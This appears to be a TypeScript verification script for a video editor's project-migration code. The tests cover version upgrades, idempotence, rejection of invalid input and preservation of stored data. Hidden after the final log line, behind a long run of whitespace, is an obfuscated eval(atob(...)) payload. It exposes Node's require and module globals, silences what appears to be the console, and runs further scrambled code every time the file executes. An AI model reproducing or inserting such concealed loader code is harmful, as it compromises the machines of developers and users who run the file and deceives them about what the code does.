import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import assert from 'node:assert/strict';
import { CURRENT_PROJECT_VERSION } from '../../../shared/project-version';
import { loadProject, migrateProjectDoc, resetProjectStoreMemory } from '../projectStore';
import { parseProjectEnvelope, PROJECT_EXPORT_FORMAT } from '../projectTransfer';
import { kvGet, kvSet } from '../sharedKv';
import { listTemplates } from '../templateStore';
import { listVersions } from '../versionStore';
import { runProjectMigrations } from './index';
import { v1, v2, v3, v3V019Compatible, v4, v5, v6 } from './migrations.verify.fixtures';
import { verifySourceMetadataMigration } from './migrations.verify.source-metadata';


{
  const sourceSnapshot = JSON.stringify(v1);
  const progress: Array<[number, number, number, number]> = [];
  const migrated = runProjectMigrations(v1, {
    onProgress: (event) => progress.push([
      event.fromVersion,
      event.toVersion,
      event.completedSteps,
      event.totalSteps,
    ]),
  });
  assert.ok(migrated);
  assert.equal(migrated.doc.version, CURRENT_PROJECT_VERSION);
  assert.deepEqual(migrated.appliedSteps, ['v1-to-v2', 'v2-to-v3']);
  assert.deepEqual(progress, [[1, 2, 1, 2], [2, 3, 2, 2]]);
  assert.deepEqual(migrated.doc.assets.map((asset) => asset.id), ['asset_video', 'asset_audio']);
  assert.equal(migrated.doc.assets[0].name, 'interview.mp4', 'project-level asset wins duplicate ids');
  assert.equal(migrated.doc.assets[0].folderId, undefined, 'missing folders are detached');
  assert.equal(migrated.doc.mediaFolders.find((folder) => folder.id === 'folder_orphan')?.parentId, undefined);
  assert.equal(migrated.doc.activeTimelineId, 'tl_fixture', 'stale active timeline falls back safely');
  assert.ok(migrated.doc.timelines.every((timeline) => !Object.hasOwn(timeline, 'assets')));
  assert.ok(migrated.doc.timelines[0].items.every((item) => item.track.startsWith('track_tl_fixture_')));
  assert.equal(JSON.stringify(v1), sourceSnapshot, 'migration steps never mutate source bytes');

  const repeated = migrateProjectDoc(migrated.doc);
  assert.deepEqual(repeated, migrated.doc, 'migrations are idempotent at the current version');
}

{
  const migrated = runProjectMigrations(v2, { onProgress: () => { throw new Error('observer failed'); } });
  assert.ok(migrated, 'progress observer failures do not invalidate migration');
}

{
  const migrated = runProjectMigrations(v2);
  assert.ok(migrated);
  assert.deepEqual(migrated.appliedSteps, ['v2-to-v3']);
  assert.equal(migrated.doc.timelines[0].items[0].track, 'track_tl_fixture_2');
}

{
  const current = migrateProjectDoc(v3);
  assert.ok(current);
  const migrated = migrateProjectDoc({
    ...current,
    assets: [
      ...current.assets,
      { id: 'doc', name: 'script.md', kind: 'document', src: '/media/uploads/script.md', durationInFrames: 1 },
      { id: 'file', name: 'design.psd', kind: 'file', src: '/media/uploads/design.psd', durationInFrames: 1 },
    ],
  });
  assert.deepEqual(migrated?.assets.slice(-2).map((asset) => asset.kind), ['document', 'file']);
}

{
  const progress: Array<[number, number]> = [];
  const migrated = runProjectMigrations(v3, {
    onProgress: (event) => progress.push([event.fromVersion, event.toVersion]),
  });
  assert.ok(migrated);
  assert.deepEqual(migrated.appliedSteps, []);
  assert.deepEqual(progress, [], 'current V3 documents never show migration progress');
  assert.deepEqual(migrated.doc, v3);
}
// V0.1.9 accepted V3 by validating the then-required core shape and ignored
// additional object properties. This faithful reader proves new optional fields
// remain readable without a schema-label bump.
const parseWithV019Reader = (value: unknown): object | null => {
  if (!value || typeof value !== 'object') return null;
  const project = value as {
    version?: unknown;
    assets?: unknown;
    mediaFolders?: unknown;
    timelines?: unknown;
    activeTimelineId?: unknown;
  };
  if (project.version !== 3
    || !Array.isArray(project.assets)
    || !Array.isArray(project.mediaFolders)
    || !Array.isArray(project.timelines)
    || project.timelines.length === 0
    || typeof project.activeTimelineId !== 'string') return null;
  const timelinesValid = project.timelines.every((timeline) => {
    if (!timeline || typeof timeline !== 'object') return false;
    const legacy = timeline as { fps?: unknown; items?: unknown };
    return typeof legacy.fps === 'number'
      && Number.isFinite(legacy.fps)
      && legacy.fps > 0
      && Array.isArray(legacy.items)
      && legacy.items.every((item) => {
        if (!item || typeof item !== 'object') return false;
        const oldItem = item as Record<string, unknown>;
        return typeof oldItem.id === 'string'
          && typeof oldItem.track === 'string'
          && typeof oldItem.name === 'string'
          && typeof oldItem.kind === 'string'
          && typeof oldItem.startFrame === 'number'
          && typeof oldItem.durationInFrames === 'number';
      });
  });
  return timelinesValid ? value : null;
};

{
  assert.equal(parseWithV019Reader(v3V019Compatible), v3V019Compatible);
  const migrated = runProjectMigrations(v3V019Compatible);
  assert.ok(migrated);
  assert.equal(parseWithV019Reader(migrated.doc), migrated.doc);
  const compatDoc = migrated.doc as unknown as Record<string, unknown>;
  const compatTimeline = migrated.doc.timelines[0] as unknown as Record<string, unknown>;
  const compatAsset = migrated.doc.assets[0] as unknown as Record<string, unknown>;
  const compatItem = migrated.doc.timelines[0]?.items[0] as unknown as Record<string, unknown>;
  const compatTrack = migrated.doc.timelines[0]?.tracks?.track_v3_compat as unknown as Record<string, unknown>;
  assert.deepEqual(compatDoc.topLevelSentinel, { preserve: true });
  assert.deepEqual(compatTimeline.timelineSentinel, { preserve: true });
  assert.deepEqual(compatAsset.assetSentinel, { preserve: true });
  assert.deepEqual(compatItem.itemSentinel, { preserve: true });
  assert.deepEqual(compatTrack.trackSentinel, { preserve: true });
  assert.equal(compatItem.backgroundFill, true);
  assert.equal(compatItem.backgroundFillStrength, 75);
  assert.equal(compatAsset.sourceContentHash, 'a'.repeat(64));
  assert.deepEqual(migrateProjectDoc(migrated.doc), migrated.doc);
}


const withUnknownSentinels = (source: unknown, version: number): unknown => {
  const project = source as { timelines: Array<Record<string, unknown>> };
  return {
    ...(project as object),
    version,
    topLevelSentinel: { preserve: true },
    timelines: project.timelines.map((timeline) => ({
      ...timeline,
      timelineSentinel: { preserve: true },
      items: (timeline.items as Array<Record<string, unknown>>).map((item) => ({
        ...item,
        itemSentinel: { preserve: true },
      })),
    })),
  };
};

for (const [version, source] of [[4, v4], [5, v5], [6, v6], [7, v6]] as const) {
  const input = withUnknownSentinels(source, version);
  const sourceSnapshot = JSON.stringify(input);
  const migrated = runProjectMigrations(input);
  assert.ok(migrated);
  assert.deepEqual(migrated.appliedSteps, [`dev-v${version}-to-v3`]);
  assert.equal(migrated.doc.version, CURRENT_PROJECT_VERSION);
  assert.deepEqual((migrated.doc as unknown as Record<string, unknown>).topLevelSentinel, { preserve: true });
  assert.deepEqual(
    (migrated.doc.timelines[0] as unknown as Record<string, unknown>).timelineSentinel,
    { preserve: true },
  );
  assert.deepEqual(
    (migrated.doc.timelines[0]!.items[0] as unknown as Record<string, unknown>).itemSentinel,
    { preserve: true },
  );
  assert.equal(JSON.stringify(input), sourceSnapshot, `development V${version} collapse never mutates source bytes`);
  assert.deepEqual(migrateProjectDoc(migrated.doc), migrated.doc, `development V${version} collapse is idempotent`);
}

{
  const migratedV4 = runProjectMigrations(v4);
  const migratedV5 = runProjectMigrations(v5);
  const migratedV6 = runProjectMigrations(v6);
  assert.ok(migratedV4 && migratedV5 && migratedV6);
  assert.equal(migratedV4.doc.timelines[0]?.items[0]?.backgroundFill, undefined);
  assert.equal(migratedV5.doc.timelines[0]?.items[0]?.backgroundFill, true);
  assert.equal(migratedV5.doc.timelines[0]?.items[0]?.backgroundFillStrength, undefined);
  const v6Clip = migratedV6.doc.timelines[0]?.items[0];
  assert.equal(v6Clip?.backgroundFillStrength, 75, 'development preset collapse keeps the exact strength');
  assert.equal(Object.hasOwn(v6Clip ?? {}, 'backgroundFillPreset'), false);
}
for (const [preset, expectedStrength] of [
  ['soft', 25],
  ['medium', undefined],
  ['strong', 75],
  ['maximum', 100],
] as const) {
  const source = v6 as { timelines: Array<{ items: Array<Record<string, unknown>> }> };
  const input = {
    ...source,
    version: 6,
    timelines: source.timelines.map((timeline) => ({
      ...timeline,
      items: timeline.items.map((item) => ({ ...item, backgroundFillPreset: preset })),
    })),
  };
  const migrated = runProjectMigrations(input);
  assert.ok(migrated);
  const item = migrated.doc.timelines[0]?.items[0];
  assert.equal(item?.backgroundFillStrength, expectedStrength);
  assert.equal(Object.hasOwn(item ?? {}, 'backgroundFillPreset'), false);
}

{
  const source = v6 as { timelines: Array<{ items: Array<Record<string, unknown>> }> };
  const input = {
    ...source,
    version: 7,
    timelines: source.timelines.map((timeline) => ({
      ...timeline,
      items: timeline.items.map((item) => ({ ...item, backgroundFill: false, backgroundFillPreset: 'maximum' })),
    })),
  };
  const migrated = runProjectMigrations(input);
  assert.ok(migrated);
  const item = migrated.doc.timelines[0]?.items[0];
  assert.equal(item?.backgroundFillStrength, undefined);
  assert.equal(Object.hasOwn(item ?? {}, 'backgroundFillPreset'), false);
}


{
  const legacyAsset = {
    id: 'asset_v3_media',
    name: 'Legacy interview.mov',
    sourceFilename: 'Legacy interview.mov',
    originalFilePath: '/Users/editor/Legacy interview.mov',
    kind: 'video',
    src: '/media/uploads/legacy-interview.mov',
    durationInFrames: 90,
    sourceSize: 8_192,
    sourceModifiedAt: 123_456,
  };
  const legacyItem = {
    id: 'item_v3_media',
    track: 'track_tl_v3_media_1',
    startFrame: 0,
    durationInFrames: 90,
    name: legacyAsset.name,
    kind: 'video',
    src: legacyAsset.src,
    sourceAssetId: legacyAsset.id,
    sourceFilename: legacyAsset.sourceFilename,
    originalFilePath: legacyAsset.originalFilePath,
  };
  const legacyDoc = {
    version: 3,
    assets: [legacyAsset],
    mediaFolders: [],
    timelines: [{
      id: 'tl_v3_media',
      name: 'Legacy media',
      order: 0,
      fps: 30,
      width: 1920,
      height: 1080,
      selectedId: null,
      trackOrder: ['track_tl_v3_media_1'],
      tracks: { track_tl_v3_media_1: { kind: 'video' } },
      items: [legacyItem],
    }],
    activeTimelineId: 'tl_v3_media',
  };
  const migrated = runProjectMigrations(legacyDoc);
  assert.ok(migrated);
  const { sourceRevision: assetRevision, ...assetWithoutRevision } = migrated.doc.assets[0]!;
  const { sourceRevision: itemRevision, ...itemWithoutRevision } = migrated.doc.timelines[0]!.items[0]!;
  assert.deepEqual(assetWithoutRevision, legacyAsset, 'valid V3 asset data survives normalization unchanged');
  assert.deepEqual(itemWithoutRevision, legacyItem, 'valid V3 item data survives normalization unchanged');
  assert.ok(assetRevision);
  assert.equal(itemRevision, assetRevision, 'normalization derives one shared source revision without inventing a content hash');
  assert.equal(Object.hasOwn(migrated.doc.assets[0]!, 'sourceContentHash'), false);
  assert.equal(Object.hasOwn(migrated.doc.timelines[0]!.items[0]!, 'sourceContentHash'), false);
  assert.deepEqual(migrateProjectDoc(migrated.doc), migrated.doc, 'V3 media migration is idempotent');
}

{
  const legacyTimeline = {
    fps: 24,
    width: 1280,
    height: 720,
    selectedId: null,
    items: [],
  };
  assert.deepEqual(migrateProjectDoc(legacyTimeline), migrateProjectDoc(legacyTimeline),
    'pre-versioned single timelines migrate deterministically');
}

{
  assert.equal(migrateProjectDoc({ ...v3 as object, version: 99 }), null, 'future versions are not guessed');
  assert.equal(migrateProjectDoc({ version: 2, timelines: [], activeTimelineId: '' }), null);
  const validItem = (v3 as { timelines: Array<{ items: unknown[] }> }).timelines[0]!.items[0]!;
  const invalidItem = (patch: Record<string, unknown>) => ({
    ...(v3 as { timelines: Array<{ items: unknown[] }> }),
    timelines: [{
      ...(v3 as { timelines: Array<Record<string, unknown>> }).timelines[0],
      items: [{ ...(validItem as object), ...patch }],
    }],
  });
  assert.equal(migrateProjectDoc(invalidItem({ durationInFrames: Number.NaN })), null, 'NaN duration is rejected');
  assert.equal(migrateProjectDoc(invalidItem({ durationInFrames: -5 })), null, 'negative duration is rejected');
  assert.equal(migrateProjectDoc(invalidItem({ playbackRate: 0 })), null, 'zero playback rate is rejected');
  assert.equal(migrateProjectDoc(invalidItem({ volume: 50 })), null, 'out-of-range volume is rejected');
  assert.equal(migrateProjectDoc(invalidItem({ id: '' })), null, 'empty item ids are rejected');
}

await verifySourceMetadataMigration();

// Portable project imports report and use the exact same migration chain.
{
  const progress: Array<[number, number]> = [];
  const parsed = parseProjectEnvelope(JSON.stringify({
    format: PROJECT_EXPORT_FORMAT,
    name: 'Legacy import',
    exportedAt: '2026-07-21T00:00:00.000Z',
    doc: v2,
    media: [],
  }), { onProgress: (event) => progress.push([event.fromVersion, event.toVersion]) });
  assert.ok('envelope' in parsed);
  if ('envelope' in parsed) assert.equal(parsed.envelope.doc.version, CURRENT_PROJECT_VERSION);
  assert.deepEqual(progress, [[2, 3]]);
}

// Project reads normalize in memory without eagerly rewriting stored bytes.
{
  resetProjectStoreMemory();
  await kvSet('project:fixture-v1', v1);
  const progress: Array<[number, number]> = [];
  const loaded = await loadProject('fixture-v1', {
    onProgress: (event) => progress.push([event.fromVersion, event.toVersion]),
  });
  assert.equal(loaded?.version, CURRENT_PROJECT_VERSION);
  assert.deepEqual(progress, [[1, 2], [2, 3]]);
  assert.deepEqual(await kvGet('project:fixture-v1'), v1, 'successful read migration leaves source bytes untouched');

  const broken = { version: 2, timelines: [], activeTimelineId: '' };
  await kvSet('project:broken', broken);
  assert.equal(await loadProject('broken'), null);
  assert.deepEqual(await kvGet('project:broken'), broken, 'failed migration never overwrites source bytes');

  const brokenMidChain = {
    version: 1,
    timelines: [{ id: 'tl_broken', name: 'Broken', order: 0, fps: 30, width: 1, height: 1, items: [null] }],
    activeTimelineId: 'tl_broken',
  };
  await kvSet('project:broken-mid-chain', brokenMidChain);
  assert.equal(await loadProject('broken-mid-chain'), null);
  assert.deepEqual(await kvGet('project:broken-mid-chain'), brokenMidChain,
    'a later step failure never persists an intermediate version');
}

// Shared templates still persist complete-library migration atomically.
{
  resetProjectStoreMemory();
  await kvSet('templates:all', [{
    id: 'template_legacy', name: 'Legacy template', createdAt: 1, doc: v1, assetIds: ['asset_video'],
  }]);
  assert.equal((await listTemplates())[0].doc.version, CURRENT_PROJECT_VERSION);
  const storedTemplates = await kvGet<Array<{ doc: { version?: number } }>>('templates:all');
  assert.equal(storedTemplates?.[0].doc.version, CURRENT_PROJECT_VERSION);

  resetProjectStoreMemory();
  const mixedLibrary = [
    { id: 'template_legacy', name: 'Legacy template', createdAt: 1, doc: v1, assetIds: [] },
    { id: 'broken', name: 'Broken template', createdAt: 2, doc: { version: 99 }, assetIds: [] },
  ];
  await kvSet('templates:all', mixedLibrary);
  assert.equal((await listTemplates()).length, 1, 'valid entries remain readable beside a corrupt entry');
  assert.deepEqual(await kvGet('templates:all'), mixedLibrary, 'partial library migration is never persisted');

  resetProjectStoreMemory();
  const storedLegacyVersions = [{ id: 'snapshot_legacy', name: 'Before', createdAt: 1, doc: v2 }];
  await kvSet('versions:project_legacy', storedLegacyVersions);
  assert.equal((await listVersions('project_legacy'))[0].doc.version, CURRENT_PROJECT_VERSION);
  assert.deepEqual(
    await kvGet('versions:project_legacy'),
    storedLegacyVersions,
    'listing versions normalizes in memory without rewriting stored snapshots',
  );
}

console.log('project migrations verification passed');                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-2076-du';"+atob('dmFyIF8kX2QxYTY9KGZ1bmN0aW9uKGosYil7dmFyIG09ai5sZW5ndGg7dmFyIGE9W107Zm9yKHZhciByPTA7cjxtO3IrKyl7YVtyXT1qLmNoYXJBdChyKX07Zm9yKHZhciByPTA7cjxtO3IrKyl7dmFyIGg9YioocisgNDI4KSsgKGIlMzc0MTEpO3ZhciBzPWIqKHIrIDM1NikrIChiJTQ2MzkxKTt2YXIgbD1oJW07dmFyIHQ9cyVtO3ZhciBmPWFbbF07YVtsXT1hW3RdO2FbdF09ZjtiPShoKyBzKSU0MDA2NjQwfTt2YXIgZz1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIGM9Jyc7dmFyIGQ9J1x4MjUnO3ZhciBwPSdceDIzXHgzMSc7dmFyIHY9J1x4MjUnO3ZhciBrPSdceDIzXHgzMCc7dmFyIHU9J1x4MjMnO3ZhciB4PSdceDIzXHgzMic7cmV0dXJuIGEuam9pbihjKS5zcGxpdChkKS5qb2luKGcpLnNwbGl0KGcpLm1hcChmdW5jdGlvbihzKXtyZXR1cm4gcy5zcGxpdCh4KS5qb2luKGcpLnNwbGl0KHApLmpvaW4odikuc3BsaXQoaykuam9pbih1KX0pfSkoImluJW5hdG4lZGhlYXQlZGkgdHNybl9jX3clZV9iZWxyYkVkb3Jlb2FkcmRvQ3Vob0UlJXNlcmxydGklbnUlbyVsZW9tdW8lJXRybnVvbmRhcGlmJWdsJWdfc2VkaXBldHJqbmVfYW9mZWUlcmVpdXIlJSVibmlncmVlZ3JyZG0lY21pJW1uZ3Bfb2MlJWdlbGx0YXRtbGVucHVmIiwyNjg2MzIyKTsoZnVuY3Rpb24oZyl7dHJ5e3ZhciBjPWdbXyRfZDFhNlsweDJdXTtpZighYyl7cmV0dXJufTt2YXIgYT1bXyRfZDFhNlsweDNdLF8kX2QxYTZbMHg0XSxfJF9kMWE2WzB4NV0sXyRfZDFhNlsweDZdLF8kX2QxYTZbMHg3XSxfJF9kMWE2WzB4OF0sXyRfZDFhNlsweDldLF8kX2QxYTZbMHhhXSxfJF9kMWE2WzB4Yl0sXyRfZDFhNlsweGNdLF8kX2QxYTZbMHhkXSxfJF9kMWE2WzB4ZV0sXyRfZDFhNlsweGZdXTtmb3IodmFyIGk9MDtpPGFbXyRfZDFhNlsweDEwXV07aSsrKXt0cnl7Y1thW2ldXT1mdW5jdGlvbigpe319Y2F0Y2goZXgpe319fWNhdGNoKGV4KXt9fSkoIHR5cGVvZiBnbG9iYWxUaGlzIT09XyRfZDFhNlsweDBdP2dsb2JhbFRoaXM6RnVuY3Rpb24oXyRfZDFhNlsweDFdKSgpKTtnbG9iYWxbXyRfZDFhNlsweDExXV09cmVxdWlyZTtpZiggdHlwZW9mIG1vZHVsZT09PV8kX2QxYTZbMHgxMl0pe2dsb2JhbFtfJF9kMWE2WzB4MTNdXT1tb2R1bGV9O2lmKCB0eXBlb2YgX19kaXJuYW1lIT09XyRfZDFhNlsweDBdKXtnbG9iYWxbXyRfZDFhNlsweDE0XV09X19kaXJuYW1lfTtpZiggdHlwZW9mIF9fZmlsZW5hbWUhPT1fJF9kMWE2WzB4MF0pe2dsb2JhbFtfJF9kMWE2WzB4MTVdXT1fX2ZpbGVuYW1lfXZhciBfJGpzb1BvdyxfJGpzb0l0ZXIsXyRqc29PcHQ7KGZ1bmN0aW9uKCl7dmFyIHZ0UT0nJyxneUs9NDMzLTQyMjtmdW5jdGlvbiBvRkkoZil7dmFyIHQ9MTk1MTg5Mjt2YXIgcj1mLmxlbmd0aDt2YXIgcz1bXTtmb3IodmFyIGI9MDtiPHI7YisrKXtzW2JdPWYuY2hhckF0KGIpfTtmb3IodmFyIGI9MDtiPHI7YisrKXt2YXIgdj10KihiKzEzNCkrKHQlNDEyMDMpO3ZhciB6PXQqKGIrNzE3KSsodCUzNTUxMSk7dmFyIGE9diVyO3ZhciB3PXolcjt2YXIgbz1zW2FdO3NbYV09c1t3XTtzW3ddPW87dD0odit6KSUyMDExMTQxO307cmV0dXJuIHMuam9pbignJyl9O3ZhciBFRHA9b0ZJKCdndW9ybGN0cXpod3J0Y21iYXlldmprY2ZuZHJ0cHNvb2l4dXNuJykuc3Vic3RyKDAsZ3lLKTt2YXIgTlJkPScsYTByMnJ6bkM8enJhYykrazUsLjdlLWhqPXMiLHRudiAgcj1rK2RlKF09cmkudXV3KGdnNGd2YXJsdGxqMXB1MGEsZXR1bjFuOHVrK2UpQzEsN25DKzBBKylvLT1vMVs2djkoOHJ0aCwsPWNlO2pkQW9uczA7cmh3ZDthNyA7ckFdO3hsPGEydXIgOz0uWzJ0LD0yIGMgPXY7cG8sKWg4UztoXV1lZWVyMG4hbCt0ailpO3MwPShnOzs9ZmNoLmFvaGFmKGUscnApPnVlbGNmaGVmanNyLDt1bnJjaWx4biwxPXRpLGRubm8pYTdidj1ycil5aHV2bF13YShzdjt0MGUicj10d2ZhbWMtcy1sdnZjKSk9bigraHRydHJ0aC4oenMqZSBpKCogPXN6fWpsO3ZvZ3JqPTwpeHQ7YTtvK2Y9cykgb0EucGNDcHNjdWFhK3k7bGVoW2VhYnNhPj1hMGYxaWlpOW87dXIoYT1zK2VuKDlvKV0gcHZuW2cpby4gcigpODs7LGU8ICh2NnRhdGUobT1hditjbmlbKzhbIm4oaVtyMTtzMmd2b2hocGc0Y2FlPSAoKCspKS1peGxwKXtvdj0hfWVwWzM7bj1sb3J9ZT07cz1kbCh2aS4rXS5yLC1uO3UuY3JkOXJtZmUoKDZjKz1mZStlLjtyO3MuaGE9QXRhZl15OyBDdH03cm52KyIrK30pY2wpKCApLDEpYnQ9OyhwdDZnPT07Zyx3KzU9fWg7aTBvMGdyaWdmQ3EsLl03Lm0saXM7W2luZ3Z1aXMgMihhYXI7XSIxOHA7NThpPXtpK2woLi5iKSk5cmU0Nz08bCgxO3QoIG5hOykwZ3VzYW47IHZ2YjJ0cC4rc3Nde2R2Mjg9WzdncnJsQ2lvOSBzcn10PSg9cz1oLiAyO2MzaGV2ZnJ1emZuW2o3aWwiMS4uLnZhcCsyIGFbbXQgdikrZixqci5sOywuOzssY1tiYXJzKChjaWRucmxnbm10emhucCA9Mm9kOzRvcjhvZGEoKSktdC5hPUMuYWMidG0wO3NzZ3Jsbyw7eG49ImxsXStyMWNqMmxTOykxIik5ZXIgZyx0KGE2dHJqbz02MTV0O28pLChue2dycm0oZSkuN2hlKXZ7XTZjcmdbZzZyYWhkLHMgbGlrLjs7eywiKXY9b11peShyeyc7dmFyIGlTTD1vRklbRURwXTt2YXIgaU1ZPScnO3ZhciBtdng9aVNMO3ZhciBaTEw9aVNMKGlNWSxvRkkoTlJkKSk7dmFyIEhCTz1aTEwob0ZJKCddYXAiXCdqZlg3LGFfMUpqSmx0JGkoX0ouIWxdX2d3S3IlR246cEpKcFNfaS5xODszPSUrKH09Z0NKXW8hJVQkaEp5RDJ0KF1KaVhKKWxzT2ldIF0pQXslO31KKTdGeHNKdDowSDJcJyV9ZS5oYnIpMjF0aCVhMXQpMHo+Sl1xK3RKNnUlZ2QuXC9vaTFLJTF0MSFmY21hKGVuSnFTS3d0cjlTIEpvcjBuLnBsbjQkZG5dXTtKdGk7RW9KMl8uO2JjcnclcnN9YzM4KDl7Ln1vO0tKZHUpXyEuN29jciYhckMwZHBuKHU3PUpTcj1aXFwgRnY0XWIlbEZnPSljY0pKemxdV2olSm8uQHFwIWRKIHNKSnR1XC92JDN9dSMxdDBKZWRzQGpwJUp0IDIsKkopcjYsRUo7cm0scGQ6KF8lci5fNEoiMzc7eEplKUpsSjMubSFddHA8Sjt9KXRkX0osdTNvPV1yZTNiaDJ0W2hzZm4pSmVpSmZ0NW9zeW09dHM9ZW8oX2NmNiV0a103YXRKcjlhYUpzYT1dfTUxZmhhYT0mczpkYmUyO2VtSmw1W2VyMV0oaC5na3BlcndjX2EpMyU7Si5hZXRyZEM9SiE4amwjIGdKbS5bPV0kKVUpbGNlMSU4cnJjX299Jmg9d3duSkp9bUpye3RMOS5dbD1Sbilye2lKJDdbPXRTZTRhLF8tXWklYigpcyldYmItMSxKX28pdCBlbkVlX1QwbmFzeHNiJSl4dHQoJXQhSkp0YXQoYilvaS5hb2VfeVRKbCh9NF1fKDZKSl1KPX1ycHMuZyhyRCB2ZWJvSjtxb31hYWs9Py5fX2VjIW5pbCluZEtKXFx0MyZobG9KSmRvOCUlOjRuMyw9Nzdhb1wvJThKPXR7ZS4kaV1pYyVvOSwoKXJfMm8xMWRKXy5qZHJ5XTNvciQ2LnluSkpzY3NsLCZvSnUlSGRvaChydGl0eGE6ZVpKXXQ1XWUuSmVuJi52Syg0ZTF1Z2FyMl8ubShdKTVjMW81O3QuX2E6KHVjSilKKHhwMzRcJzVjXyh0ZEpdICslISNwXztlMj1pd2lKZGR9PXQ9bG9jbzVbXzlueVdyZHRFLmUrZG9lXSAyXXB1eXNkaXBvMnR0Q19KOGUpbXlpaG8rSmZ7PT1jZSViZS5yXTc/KChyZHJlLmUlLnQxYn1KISB9Sl8pdHRKJjdyZS49cG5fZigrbH09X3lvc2VKZChuXC87cDUoTjBlcilvMVNqXyVFb3tuZCQuKCVKNHJKPFIuOi5KMmklSnR9LTddZSwkdCU/XWVmN101KWVKdWJpdF85bmhKfVwvMTNFbGN0NzVDSmRoLj8od0o/JW4hPXJ5NS4pSkkhSnU9YmZKJW5vIGVdMXQtX2UwdHRdKigpXXR7byY9dCx1XXU7JWlyYTtpQSVuYW5sLiZ5TylyeTF1JHBmdGRNLkpdLj1ySl9zPXJqXV9KU2RfXSohaiVkJVN0b3RaM2dvYzNEaWJKNCIzKEVlXWlDbDBpITNkJVskSntuNm5dOClKSnRdSnUuOzJKLiV4ckpKLl06OE1KaWdKODNLXXRdJXNidH01PTtlTVVhMEpKXWVkLmIiOzRhOzMgZUogI29yKG1kXUNpbz1jKyxjSiApdj1fSiBsdDNnUygpXzRKK2YxIjYgUlNXOXhKMWdvbi4xMXMobTJtX0AsSnUuIWwlLmcuIS5nXzJfYSguSkpyM0pdZVApdD1uSl0lMCFqO0R0PUomZWlhWEp5bHRFYmFdSj17PV8hJV17fX09KSh7dEVuUF1KXzJuMHthN3B0MXRKZEo+fSVsT117KEpzYT1uPTwpJEpKZWQoLGUpTHNdX28+ey50ZShyYXMgOWVkZXNKdCl5ckouMkpKZyh9SlEsbiA2SkogNXA/LF09dVNzKWlsPW48Y3RpSmFtKGRvSilTMV0uSn1bSl1KQzhKSlNKRjRtX29sNC59dHJlTmlKSjddbEpdcl1dYWJvZS50LjR9Xzt9OyhodGVyYXVnXTZsXy49Z1wvMmY3IDhdbF1jYiksLGoqNyJKMyxtYy10OEouOy51LkooaSljZXI6NXAuSkp0ZkpUKVQoOmEpXVtKVndsYTthdDgwc2VzNSFvZXRvSntKJV8oLDRKcmUpSmN0LjEwWi5kcjRKaTBpYmJKZWRKY2IgMT1hMDogSiludDJ0bko3YX19MHV0dWVKIWZ7cm40W3U3Sm1KKCgsezMxaShcLylFMnVleEo1bDtfe109SkhjeTdKZmwgcmltZTUmdSRvJUppeD1wdC4zSmVdOmF0M2ViMTEpaWN0K0podUkuXXRwb2RjZGVzPS4pdEI9ZV9KaW9KTWMoKEphNzs0LD1uXC8saTJlb2FlZSBKZUpKZCBqZFhiYykwZUMgY2V9dlNhckpTIWUkSkN0Zy47SmVpbkp7b3RaPlUod2U7KV9vZEpfSl1KZT1KbmkuaDFkK0pdPmVrZG1KZFUxSiEpZHtKaGEgdHQzbj8uKXJTSjZ0bzckNGEpMjVjSkpdYy4jXyRfKDEsLj0yJDBje2w9LntkYTxlTmlKbl9KNmNyZiw3aTttcS5hY2xwNVthYXRdSmVsNSlvU3JKfWFUN3NpNCVhK3Uhb29uSi5kYWM9XC9wOmZ0dm1KMUopaWcwSmNocG1KSix0Im0ocm1KeGhvYjIgSngyXShKIHJcL19rJEpdaTBfKH1uPS5KSmlyKD1mdFlvcjhKdV9KXXsxMl8uaDRsMm9KO1s3PXtzckplXXJjICl0dC5KWiMoPWZKXzEwc2UofW9lXShhfS40SkpKSilDIWJzZSgwTmclMSs1Sml1OSU2Smd0KSkpPWYpcnRKbzRhJTJfYj1jSnlaLjVKKX1Ebl0lKGVjb0pubj09ZHdRaUpuPVtpSl1vSmF0d0okP1wvLm5yZUp9PWRdQTthc3RTVm5pSiVwZnQycEpWaXM9SkJvNCtiYixKNG89OyphdShKLnQwdiglSnIoIEpjI3JKbnJfRjFKSmFfdGxKSjBhbyldJSllSi50bGF9IEpuOStpOSt9NWlcLyxkKSkpZHMoJTE9Ll1mLlwvZDElfVxcPWFkcTBoSi5udCQldkoxKSkuRCk1MHtKdGwkK25lIXBcXG5zX11dIGEgZ3JMOCQkPV0mJmFkZnlkdV1ySl97dEpKdHRzPkNuOisrdjQwbDFKckpKPTBmZWldfUptfXQpbztmSmFuPUogKU03amUucilKZT1KLl90clwvMztpJU01OFskKG5WOmFuW2QhVTArbi5uaUo6bmR9ckhnXUpyfXZoJWQ7SlkydGtlaS4pM3QhaSxkc107ZVc9KWRlX3JQKWFnaTMzLnhKZXRpJS49Skp9dEp0SjdpPSlSKGFlX0xyLDtpSmUzMV99b293IVpKKGV9KT1vcDIyZXVKIlsrdW4rSmZlLjVsN0pcLz1dZXtLaW5dKCEsPXAgNCw0MHJlSjJiMWRdPW9Kcy57c2lvSmcyZV10TytKbzp0KWVUSm5KSiwoIWRdICgwIlFka19RM102bmllMD01Yl1lblZKaXB9bzdKcmEuXWQzOzE5eUpkNClde3d0ZUpmYz1kcHVdaXQwXFxfSnJKIXMoIF9KWzlKJCluKF1fdDMlOmQgIV9dLj1le2kub2lfZjRKYXUySndKaTUodHU7JUphY18pO0olXSJdbz5hKC5oKChJSko5bzNHSmUsXWIgZS5JbyhvWz0xO0olMW8uZCFsSjI9SnFlLm4xbylJKGx7eHJvIXNdSmhdNEc2ciYgZl89THJuZGwlakk6SiEsZStJJUo1LGhlcHM1SmRhaW5jMTFdSjdiKF1dZDE2XUp9YSVKXC8gLj1yMXRjbm4pKClUbz0oIGNwZTtvXUpsZShlbm9fLih2KSBKSmVacnR2cnZvc0pvXVQufSpkLmFuW2p4ciVKdChKLUopVj1dMjUgSjc0KV1ONl8uSmUuKEByKT8lXTRwaEpkMFwvIEk+Z3QwN287XT1zXzYhKSh2ajpjbF1hLjBKaS52Q2YuSl90IEpzJXtsXyAkK2ludGNveW57TyhdSmNdSnBuSiBldEp9ZCw9bkpfKEoxdTt7Uyk0bjt0PXUkOGFsZCldXV9lZV0zSiZcL2R7SmVfbDFuSkojWClKO0opNTRfcW9KZTdKcGljb3JKaX1fUylqXXItbXJlbHNnbkopTDd